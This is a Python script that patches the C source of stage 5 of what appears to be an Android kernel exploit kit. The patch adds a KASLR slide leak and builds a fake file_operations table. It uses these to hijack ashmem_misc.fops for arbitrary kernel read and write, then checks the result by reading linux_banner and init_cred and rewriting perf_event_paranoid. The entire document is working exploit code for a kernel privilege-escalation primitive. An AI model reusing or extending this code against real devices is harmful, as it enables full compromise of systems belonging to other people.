import io

base = r'D:\AI Project\NOH-AN01-Kit\probe\stage5.c'
s = io.open(base, encoding='utf-8').read()
slide_block = io.open(r'D:\AI Project\_work\slide_block.c', encoding='utf-8').read()

# 1) insert slide + kread/kwrite block after PSELECT_WORDS define
anchor = '#define PSELECT_WORDS 5\n'
assert anchor in s
s = s.replace(anchor, anchor + '\n' + slide_block + '\n', 1)

# 2) build_payload target / fake_fops
old = '''  binwrite_target = payload_base + SCRATCH_OFF;
'''
new = '''  binwrite_target = g_text + OFF_ASHMEM_MISC_FOPS;
'''
assert old in s
s = s.replace(old, new, 1)

old = '''    /* ---- fake_fops 区域（oracle: 只当 rb_erase 的 parent 节点） ---- */
    put64(p, FOPS_OFF + 0x00, CANARY_PARENT_PC);
    put64(p, FOPS_OFF + 0x08, CANARY_PARENT_R);
    put64(p, FOPS_OFF + 0x10, CANARY_PARENT_L);
'''
new = '''    /* ---- fake_fops：既是 rb_erase 的 parent 节点，也是真 file_operations ---- */
    put64(p, FOPS_OFF + 0x00, 0);                                        /* owner */
    put64(p, FOPS_OFF + 0x08, 0);                                        /* llseek（随后被 rb_erase 改写成 target） */
    put64(p, FOPS_OFF + 0x10, g_text + OFF_CONFIGFS_READ_FILE);          /* read */
    put64(p, FOPS_OFF + 0x18, g_text + OFF_CONFIGFS_WRITE_BIN);          /* write */
    put64(p, FOPS_OFF + 0x48, g_text + OFF_ASHMEM_IOCTL);                /* unlocked_ioctl */
    put64(p, FOPS_OFF + 0x58, g_text + OFF_ASHMEM_MMAP);                 /* mmap */
    put64(p, FOPS_OFF + 0x68, g_text + OFF_ASHMEM_OPEN);                 /* open */
    put64(p, FOPS_OFF + 0x78, g_text + OFF_ASHMEM_RELEASE);              /* release */
'''
assert old in s
s = s.replace(old, new, 1)

# 3) main: slide leak before prepare_kernel_page
old = '''  if (!prepare_kernel_page()) {'''
new = '''  if (!leak_slide(&g_slide)) { LOG("[-] KASLR slide leak failed"); return 2; }
  g_text = SLIDE_LINK_BASE + g_slide;
  LOG("[+] KASLR slide=%llx image_text=%llx ashmem_misc.fops=%llx",
      (unsigned long long)g_slide, (unsigned long long)g_text, (unsigned long long)(g_text + OFF_ASHMEM_MISC_FOPS));
  if (!prepare_kernel_page()) {'''
assert old in s
s = s.replace(old, new, 1)

s = s.replace('LOG("==== stage34 start ==== uid=%d pid=%d", getuid(), getpid());',
              'LOG("==== stage5 start ==== uid=%d pid=%d", getuid(), getpid());', 1)

# 4) replace tail from oracle_check call to end
idx = s.index('  int hit = oracle_check();')
tail = '''  /* ---------- 阶段 5 判定：ashmem_misc.fops 劫持 + configfs kRead/kWrite ---------- */
  int pass = 0;
  int hfd = -1;
  {
    hfd = open("/dev/ashmem", O_RDWR | O_CLOEXEC);
    LOG("[*] hijack: open(/dev/ashmem) fd=%d errno=%d", hfd, errno);
    if (hfd >= 0) {
      char lbuf[64];
      memset(lbuf, 0, sizeof(lbuf));
      ssize_t kr = noh_kread(hfd, (uintptr_t)(g_text + OFF_LINUX_BANNER), lbuf, 40);
      LOG("[*] kread(linux_banner) ret=%zd errno=%d str='%.32s'", kr, errno, lbuf);
      int banner_ok = (kr == 40 && strncmp(lbuf, "Linux version 4.14.116", 23) == 0);
      uint64_t cur = 0;
      ssize_t r1 = noh_kread(hfd, binwrite_target, &cur, 8);
      LOG("[*] kread(ashmem_misc.fops slot) ret=%zd value=%016llx expect=%016zx -> %s",
          r1, (unsigned long long)cur, (size_t)fake_fops,
          (r1 == 8 && cur == (uint64_t)fake_fops) ? "HIJACKED" : "MISMATCH");
      if (r1 == 8 && cur == (uint64_t)fake_fops) {
        /* 立刻还原全局 fops（私有 fd 的 f_op 已绑定 fake_fops） */
        uint64_t real_fops = g_text + OFF_ASHMEM_FOPS;
        ssize_t w1 = noh_kwrite(hfd, binwrite_target, &real_fops, 8);
        uint64_t back = 0;
        ssize_t r2 = noh_kread(hfd, binwrite_target, &back, 8);
        LOG("[*] restore ashmem_misc.fops: kwrite=%zd kread=%zd value=%016llx %s",
            w1, r2, (unsigned long long)back, back == real_fops ? "RESTORED" : "RESTORE_FAIL");
        /* kwrite 自检：perf_event_paranoid 读原值→写回同值→再读 */
        uint32_t pep = 0, pep2, pep3 = 0;
        ssize_t p1 = noh_kread(hfd, (uintptr_t)(g_text + 0x02d1a5f4ULL), &pep, 4);
        pep2 = pep;
        ssize_t p2 = noh_kwrite(hfd, (uintptr_t)(g_text + 0x02d1a5f4ULL), &pep2, 4);
        ssize_t p3 = noh_kread(hfd, (uintptr_t)(g_text + 0x02d1a5f4ULL), &pep3, 4);
        LOG("[*] kwrite self-test perf_event_paranoid: read=%zd/%u write=%zd readback=%zd/%u",
            p1, pep, p2, p3, pep3);
        /* kread 自检 2：读 init_cred（.data） */
        uint64_t ic[20];
        memset(ic, 0, sizeof(ic));
        ssize_t q1 = noh_kread(hfd, (uintptr_t)(g_text + OFF_INIT_CRED), ic, sizeof(ic));
        LOG("[*] init_cred kread=%zd usage=%llu uid=%llu cap_permitted=%016llx security=%016llx user_ns=%016llx",
            q1, (unsigned long long)(ic[0] & 0xffffffffULL), (unsigned long long)((ic[0] >> 32) & 0xffffffffULL),
            (unsigned long long)ic[6], (unsigned long long)ic[15], (unsigned long long)ic[17]);
        pass = (banner_ok && w1 == 8 && r2 == 8 && back == real_fops && p2 == 4 && p3 == 4);
      }
    }
  }
  LOG("[%s] stage5 %s", pass ? "+" : "-",
      pass ? "HIT: fops hijack + configfs kRead/kWrite OK" : "FAIL");
  LOG("==== stage5 end ====");
  if (g_logfd >= 0) close(g_logfd);
  if (!pass && hfd >= 0) {
    /* 不确定是否已劫持：保活进程/回收 socket，避免 payload 页被释放悬空 */
    for (;;) sleep(600);
  }
  return pass ? 0 : 10;
}
'''
s = s[:idx] + tail
io.open(base, 'w', encoding='utf-8', newline='\n').write(s)
print('patched stage5.c len', len(s))
